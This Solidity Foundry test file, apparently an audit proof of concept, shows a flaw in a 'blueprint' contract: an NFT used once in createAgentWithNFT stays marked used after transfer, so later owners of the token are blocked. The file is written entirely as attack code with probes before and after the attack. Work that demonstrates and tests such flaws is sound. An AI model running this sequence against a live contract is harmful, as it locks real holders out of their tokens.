// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract SimpleNFT_434_L08_r1 {
    mapping(uint256 => address) public ownerOf;

    function mint(address to, uint256 id) external {
        ownerOf[id] = to;
    }

    function transferFrom(address from, address to, uint256 id) external {
        require(ownerOf[id] == from, "not owner");
        require(msg.sender == from, "not authorized");
        ownerOf[id] = to;
    }
}

contract Exploit_434_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        SimpleNFT_434_L08_r1 nft = new SimpleNFT_434_L08_r1();
        blueprint.setNFTContractAddress(address(nft));

        address alice = address(0xA11CE1);
        address bob = address(0xB0B);
        address carol = address(0xCA201);

        nft.mint(alice, 123);
        nft.mint(carol, 456);

        // Before probe: Carol uses a fresh unused NFT (456) successfully
        bytes memory dataBefore = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            keccak256("before"), "proposal", address(0), "https://server", uint256(456)
        );
        vm.prank(carol);
        bool okBefore = _probe("nftAgentCreation", address(blueprint), dataBefore);
        assertTrue(okBefore, "before probe failed");

        // Attack: Alice creates agent with NFT 123, then transfers to Bob, then Carol
        vm.prank(alice);
        blueprint.createAgentWithNFT(keccak256("alice"), "proposal", address(0), "https://server", 123);

        vm.prank(alice);
        nft.transferFrom(alice, bob, 123);

        // Bob's attempt reverts
        vm.prank(bob);
        vm.expectRevert("NFT token id already used");
        blueprint.createAgentWithNFT(keccak256("bob"), "proposal", address(0), "https://server", 123);

        vm.prank(bob);
        nft.transferFrom(bob, carol, 123);

        // After probe: Carol (new owner) attempts to use NFT 123, should revert
        bytes memory dataAfter = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            keccak256("carol"), "proposal", address(0), "https://server", uint256(123)
        );
        vm.prank(carol);
        bool okAfter = _probe("nftAgentCreation", address(blueprint), dataAfter);
        assertFalse(okAfter, "after probe should revert");
    }
}
